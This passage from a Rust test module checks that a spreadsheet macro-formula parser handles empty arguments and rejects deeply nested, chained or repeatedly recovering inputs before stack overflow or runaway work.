        let expr = parse_formula(r#"=IF(SET.NAME("var",137),InvokeChar(),)"#).unwrap();
        assert_eq!(expr.text, r#"IF(SET.NAME("var",137),InvokeChar(),)"#);
        let ExprKind::FunctionCall { args, .. } = expr.kind else {
            panic!("expected function call");
        };

        assert_eq!(args.len(), 3);
        assert!(matches!(args[2].kind, ExprKind::Empty));
    }

    #[test]
    fn rejects_deep_expression_nesting_before_stack_overflow() {
        let nested_groups = format!("={}1{}", "(".repeat(300), ")".repeat(300));
        assert!(parse_formula(&nested_groups).is_err());

        let unary_chain = format!("={}1", "-".repeat(300));
        assert!(parse_formula(&unary_chain).is_err());

        let nested_raw_call_argument = format!("={}1{}", "A(".repeat(300), ")".repeat(300));
        assert!(parse_formula(&nested_raw_call_argument).is_ok());
    }

    #[test]
    fn rejects_deep_expression_wrapping_before_stack_overflow() {
        let postfix_chain = format!("=1{}", "%".repeat(300));
        assert!(parse_formula(&postfix_chain).is_err());

        let call_postfix_chain = format!("=A(){}", "()".repeat(300));
        assert!(parse_formula(&call_postfix_chain).is_err());

        let binary_chain = format!("=1{}", "+1".repeat(300));
        assert!(parse_formula(&binary_chain).is_ok());
    }

    #[test]
    fn parser_work_budget_rejects_repeated_recovery() {
        let formula = format!(
            "=FORMULA.FILL({})",
            std::iter::repeat_n("GET.WORKSPACE(42),}}}}", 64).collect::<String>()
        );
        let tokens = lex(&formula).unwrap();

        let err = parse_formula_tokens(&formula, tokens, 32).unwrap_err();
        assert!(err.to_string().contains("parser work budget exhausted"));
    }
}
